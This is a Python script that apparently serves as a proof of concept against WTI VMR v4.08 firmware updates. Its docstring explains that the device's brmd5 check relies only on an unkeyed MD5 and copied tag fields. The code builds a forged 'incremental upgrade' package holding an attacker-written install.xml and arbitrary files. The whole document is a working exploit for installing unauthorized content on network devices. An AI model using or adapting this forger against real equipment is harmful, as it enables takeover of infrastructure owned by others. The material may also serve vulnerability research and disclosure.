#!/usr/bin/env python3
"""B09-02 (WTI VMR v4.08) - build an "incremental upgrade" package the way /bin/brmd5 accepts it.

An incremental package is what firm.sh calls "a tar file AND have an install.xml file":
    bzip2 tar archive  +  the same 112-byte WTI trailer as a full image, except that the
    unit-type field is INCUPDATE1****** instead of VMR***********1A:
        <80 bytes of tag fields> | <16 raw bytes: MD5 of everything before this field> | INCUPDATE1******
brmd5 checks only the MD5 and the tag fields - all of them are written by whoever builds the
file, no key is involved.  The tag fields are copied from the official image.

usage: python3 -I forge_incremental.py <official.img> <out.pkg> install.xml [FILE ...]
       (FILEs are stored under their basename next to install.xml; a FILE may be given as
        NAME=HOSTFILE to choose the member name)
"""
import argparse
import bz2
import hashlib
import io
import os
import tarfile

ap = argparse.ArgumentParser()
ap.add_argument("orig", help="official image: the five tag fields of its trailer are copied")
ap.add_argument("out", help="the incremental package to write")
ap.add_argument("xml", help="install.xml written by the attacker")
ap.add_argument("files", nargs="*")
a = ap.parse_args()
os.umask(0o022)
tags = open(a.orig, "rb").read()[-112:-32]           # first five 16-byte fields of the official file
assert tags[64:80] == b"FLASH8BIT*******", "unexpected official trailer"
unit = b"INCUPDATE1******"
buf = io.BytesIO()
with tarfile.open(fileobj=buf, mode="w") as tf:      # plain (uncompressed) tar, USTAR names
    def add(name, path):
        ti = tarfile.TarInfo(name)
        data = open(path, "rb").read()
        ti.size, ti.mode, ti.uid = len(data), 0o755 if os.access(path, os.X_OK) else 0o644, 0
        ti.mtime = 0
        tf.addfile(ti, io.BytesIO(data))
    add("./install.xml", a.xml)
    for f in a.files:
        name, _, path = (f.partition("=") if "=" in f else (os.path.basename(f), "=", f))
        add("./" + name, path)
body = bz2.compress(buf.getvalue(), 9)
digest = hashlib.md5(body + tags).digest()
out = body + tags + digest + unit
open(a.out, "wb").write(out)
print(f"wrote {a.out}: {len(out)} bytes = bzip2 tar {len(body)} bytes + 80 tag bytes + MD5 + {unit.decode()}")
names = ["./install.xml (" + " ".join(open(a.xml).read().split()) + ")"]
names += ["./" + (f.partition("=")[0] if "=" in f else os.path.basename(f)) for f in a.files]
print("members: " + ", ".join(names))
